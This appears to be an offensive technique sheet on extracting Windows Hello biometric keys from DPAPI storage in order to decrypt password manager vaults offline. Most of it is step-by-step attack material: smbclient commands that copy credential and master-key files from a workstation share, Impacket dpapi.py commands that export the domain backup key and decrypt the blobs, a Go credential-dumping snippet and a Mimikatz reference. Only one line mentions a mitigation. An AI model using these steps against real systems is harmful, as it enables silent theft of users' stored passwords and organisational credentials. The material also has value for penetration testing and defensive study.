# DPAPI Credential Extraction for Password Manager Vault Decryption

Password managers w/ Windows Hello biometric unlock may store vault's derived key in DPAPI credential storage. Two paths: (1) Domain admin — retrieve DPAPI-protected creds via SMB, obtain domain DPAPI backup key from DC via Impacket, decrypt offline; (2) Local user — any process running as logged-in user calls `CredEnumerateW` to retrieve biometric key directly w/ no PIN/fingerprint prompt. Both bypass vault master password entirely.

## Indicators

- Password manager desktop app has Windows Hello biometric unlock enabled
- App stores derived/biometric key via `CredWriteW` into Credential Manager (`cmdkey /list` or `%AppData%\Microsoft\Credentials\`)
- DPAPI credential target matches `<AppName>_biometric/<user-uuid>_masterkey_biometric`
- Vault stored locally as encrypted file (`data.json` etc.) in `%AppData%\<AppName>\`
- Domain DPAPI backup key accessible to domain admins via DC

---

## Key Hierarchy

```
Master password → derived key (= biometric key when Windows Hello enabled)
→ account encryption key (cryptoSymmetricKey)
→ private key + organizational keys
→ individual vault credentials
```

Encryption: `{type}.{iv}|{data}|{mac}` — type 2 = AES-CBC-256 + HMAC-SHA-256.

---

## Path A: Domain Admin — Offline Vault Extraction

```bash
# Step 1: Retrieve files via SMB
smbclient //WORKSTATION/C$ -U 'DOMAIN/Administrator'
get \Users\<user>\AppData\Roaming\<AppName>\data.json
get \Users\<user>\AppData\Roaming\Microsoft\Credentials\<credential-hash>
get \Users\<user>\AppData\Roaming\Microsoft\Protect\<SID>\<master-key-guid>

# Step 2: Export domain DPAPI backup key from DC
dpapi.py backupkeys -t 'DOMAIN/Administrator:<password>@dc.domain' --export
# Produces backupkey.pvk

# Step 3: Decrypt DPAPI master key
dpapi.py masterkey -pvk backupkey.pvk -file ./<master-key-guid>
# Output: Decrypted key: 0xad695...

# Step 4: Decrypt biometric key from DPAPI credential blob
dpapi.py credential -f ./<credential-hash> -key 0xad695...
# Output: Target: <AppName>_biometric/<uuid>_masterkey_biometric
#         Unknown: "6PN6Y9wkXjrHvDCijM7fhkNrDL8PI/dc70m9XoSqxDE="

# Step 5: Decrypt vault
python vault-decrypt.py --data data.json --key "6PN6Y9wkXjrHvDCijM7fhkNrDL8PI/dc70m9XoSqxDE="
```

---

## Path B: Local User — Direct DPAPI via CredEnumerateW

```go
// Any process running as user — no Windows Hello prompt required
creds, _ := wincred.List()
for _, cred := range creds {
    credentialBlob, _ := decodeUTF16LE(cred.CredentialBlob)
    fmt.Printf("%s:\n    * %s\n", cred.UserName, credentialBlob)
}
// Outputs biometric key directly
```

`CredEnumerateW` by design returns all user credentials w/o additional auth. Vulnerability: app stores high-value secret here w/o additional protection.

---

## Validation

```powershell
cmdkey /list
# Look for: <AppName>_biometric/<uuid>_masterkey_biometric

# Local path: CredEnumerateW via Go wincred.List(), PowerShell Get-StoredCredential, or Mimikatz dpapi::cred
# Domain path: dpapi.py backupkeys → masterkey → credential

python vault-decrypt.py --data data.json --key "<extracted-biometric-key-base64>"
```

```bash
dir "C:\Users\*\AppData\Roaming\<AppName>\data.json"
dir "C:\Users\*\AppData\Roaming\Microsoft\Credentials\"
```

---

## Key Takeaways

- `CredEnumerateW` requires no Windows Hello auth — any user-context code reads credentials stored via `CredWriteW`, including password manager biometric keys
- DPAPI domain backup key enables offline decryption of any DPAPI-protected secret from any domain-joined workstation — domain admins extract vault keys silently w/o touching target
- Vault data file + biometric key = full offline decryption; vault data typically stored locally w/o extra encryption
- Mitigated implementations use `KeyCredentialManager` API instead of `CredWriteW` → invokes Windows Hello for each decryption op, preventing extraction w/o user interaction
- Org credentials require RSA private key → org keys → credentials, but same biometric key initiates full chain
- Tools: Impacket `dpapi.py`, Go `wincred`, Mimikatz `dpapi::cred`, custom vault decryption script
